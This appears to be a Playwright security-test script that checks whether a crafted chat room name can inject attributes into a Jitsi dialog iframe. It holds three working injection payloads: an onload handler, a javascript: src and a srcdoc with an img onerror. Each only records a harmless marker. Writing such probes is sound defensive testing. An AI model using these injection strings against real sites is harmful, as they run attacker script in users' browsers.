// Probe: chat-m-jitsi-dialog (JitsiDialog.js:136) builds the wct-iframe JSON template with the raw room name.
// A shared link with a room name containing " adds own keys; wct-iframe sets every key as iframe attribute (Iframe.js:35).
// Cases: onload handler, javascript: src (duplicate key, last wins), srcdoc. Payloads only push a marker into self.__xss.
// Logs the markers before and after opening the dialog (jitsi-dialog-show-event).
// Usage: node jitsi-room-check.mjs [chromium|firefox] [case: normal|onload|src|srcdoc] [base url]
import { chromium, firefox } from 'playwright'
import { randomUUID } from 'node:crypto'

const engine = process.argv[2] || 'chromium'
const name = process.argv[3] || 'onload'
const base = process.argv[4] || (process.env.DCN_URL || 'http://localhost:4200')
const id = randomUUID().slice(0, 8)
const cases = {
  normal: `chat-${id}`,
  onload: `chat-${id}", "onload": "self.__xss.push('onload')", "x": "`,
  src: `chat-${id}", "src": "javascript:parent.__xss.push('src')", "x": "`,
  srcdoc: `chat-${id}", "srcdoc": "<img src=probe-img onerror=parent.__xss.push('srcdoc')>", "x": "`
}
const browser = engine === 'firefox' ? await firefox.launch() : await chromium.launch({ channel: 'chromium' })
const page = await (await browser.newContext()).newPage()
const errors = []
const blocked = []
page.on('pageerror', error => errors.push(error.message.slice(0, 200)))
page.on('console', msg => { if (/trusted|Content.Security|CSP|refused/i.test(msg.text())) blocked.push(msg.text().slice(0, 200)) })
await page.addInitScript(() => { self.__xss = [] })
await page.route('**/meet.mgrs.dev/**', route => route.fulfill({ status: 200, contentType: 'text/html', body: 'jitsi stub' }))
await page.goto(`${base}/?page=/chat&room=${encodeURIComponent(cases[name])}`)
await page.waitForFunction(() => !!self.Environment, null, { timeout: 90000 })
await page.waitForTimeout(8000)
await page.keyboard.press('Escape')
console.log('markers before opening the dialog:', JSON.stringify(await page.evaluate(() => self.__xss)))
await page.evaluate(() => (self.Environment?.activeRoute || document.body).dispatchEvent(new CustomEvent('jitsi-dialog-show-event', { bubbles: true, composed: true })))
await page.waitForTimeout(5000)
const result = await page.evaluate(() => {
  const findDeep = (root, selector, acc = []) => {
    acc.push(...root.querySelectorAll(selector))
    root.querySelectorAll('*').forEach(el => { if (el.shadowRoot) findDeep(el.shadowRoot, selector, acc) })
    return acc
  }
  return findDeep(document, 'iframe').map(iframe => Array.from(iframe.attributes).map(a => `${a.name}=${a.value.slice(0, 90)}`))
})
console.log(name, engine, 'iframes:', JSON.stringify(result, null, 1))
console.log('markers run:', JSON.stringify(await page.evaluate(() => self.__xss)))
console.log('blocked (console):', JSON.stringify(blocked))
console.log('page errors:', JSON.stringify(errors))
await browser.close()
